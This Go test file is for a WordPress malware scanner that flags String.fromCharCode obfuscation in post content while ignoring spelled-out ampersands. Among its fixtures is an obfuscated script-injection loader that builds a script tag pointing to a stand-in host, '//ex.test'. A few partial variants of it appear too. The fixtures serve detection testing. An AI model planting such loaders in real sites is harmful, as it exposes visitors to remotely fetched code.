package checks

import (
	"fmt"
	"strings"
	"testing"
)

// A site's own script may spell out a character WordPress rewrites in post
// content. Hiding any other text, however it is split across calls, is
// obfuscation.
func TestFromCharCodeHidesText(t *testing.T) {
	for _, tc := range []struct {
		content string
		hides   bool
	}{
		{`url = base + String.fromCharCode(38) + "page=2";`, false},
		{`q = String.fromCharCode( 34, 39 ) + String.fromCharCode(0x26) + String.fromCharCode(10);`, false},
		{`STRING.FROMCHARCODE(38)`, false},
		{`String.fromCharCode(104,116,116,112)`, true},
		{`String.fromCharCode(104)+String.fromCharCode(116)+String.fromCharCode(116)`, true},
		{`a=String.fromCharCode(38);b=".workers"+String.fromCharCode(46)+"dev"`, true},
		{`String.fromCharCode(60)+"script"`, true},
		{`String.fromCharCode(c)`, true},
		{`String.fromCharCode(38+1)`, true},
		{`String.fromCharCode(/* x */38)`, true},
		{`String.fromCharCode.apply(null, codes)`, true},
		{`String.fromCharCode(...codes)`, true},
		{`codes.map(String.fromCharCode)`, true},
		{`String.fromCharCode(38`, true},
		{`String.fromCharCode()`, true},
		{`String.fromCharCode(38,)`, true},
		{`string.fromcharcode(104)`, true},
		{`String.fromCharCode(046)`, true},
		{`String.fromCharCode(0o46)`, true},
		{`String.fromCharCode(3_8)`, true},
		{`String.fromCharCode(+38)`, true},
		{`String.fromCharCode(0x-26)`, true},
		{`String.fromCharCode(3e1)`, true},
		{`var s=document.createElement(String.fromCharCode(115,99,114,105,112,116));s.src=String.fromCharCode(47,47,101,120,46,116,101,115,116);document.head.appendChild(s)`, true},
	} {
		if got := fromCharCodeHidesText(tc.content); got != tc.hides {
			t.Errorf("fromCharCodeHidesText(%q) = %t, want %t", tc.content, got, tc.hides)
		}
	}
}

func fromCharCodePatternIndex(t *testing.T) int {
	t.Helper()
	for i, p := range dbMalwarePatterns {
		if p.pattern == "String.fromCharCode" {
			return i
		}
	}
	t.Fatal("no fromCharCode pattern")
	return -1
}

func TestCheckWPPostsReportsOnlyHiddenFromCharCodeText(t *testing.T) {
	idx := fromCharCodePatternIndex(t)
	previous := runMySQLQuery
	runMySQLQuery = func(_ wpDBCreds, query string) []string {
		if !strings.Contains(query, "post_content_filtered") {
			return nil
		}
		return []string{
			fmt.Sprintf("%d\t31\t<script>u=base+String.fromCharCode(38)+'per_page=10';</script>", idx),
			fmt.Sprintf("%d\t32\t<p onfocus='s.src=String.fromCharCode(47,47,101,120)'>", idx),
		}
	}
	t.Cleanup(func() { runMySQLQuery = previous })

	var got []string
	for _, f := range checkWPPosts("alice", wpDBCreds{dbName: "wp"}, "wp_") {
		if f.Check == "db_post_injection" {
			got = append(got, f.Details)
		}
	}
	if len(got) != 1 || !strings.Contains(got[0], "Affected post IDs: 32") || strings.Contains(got[0], "31") {
		t.Fatalf("findings = %q, want only post 32", got)
	}
}

func TestClassifyMalwareRowIgnoresSpelledOutAmpersand(t *testing.T) {
	if _, _, ok := classifyMalwareRow(`<script>u=a+String.fromCharCode(38)+b</script>`, true); ok {
		t.Fatal("spelled-out ampersand classified as malware")
	}
	if _, desc, ok := classifyMalwareRow(`<script>x=String.fromCharCode(104,116)</script>`, true); !ok || !strings.Contains(desc, "fromCharCode") {
		t.Fatalf("hidden text not classified: ok=%t desc=%q", ok, desc)
	}
}

func TestVerifyDBPostInjectionResolvesSpelledOutAmpersand(t *testing.T) {
	details := "Database: alice_wp\nAffected post IDs: 31\nPattern: String.fromCharCode"
	msg := "WordPress posts contain JavaScript obfuscation (fromCharCode) (account: alice, 1 posts)"
	withWPVerifyDiscovery(t, "alice", "alice_wp", "wp_")
	withRootQuery(t, func(_, query string, _ ...any) ([]string, error) {
		if strings.Contains(query, "LIKE") {
			return []string{"31\t<script>u=a+String.fromCharCode(38)+b</script>\t"}, nil
		}
		return nil, nil
	})
	if res := verifyDBPostInjection(msg, details); !res.Checked || !res.Resolved {
		t.Fatalf("spelled-out ampersand kept the finding open: %+v", res)
	}
}
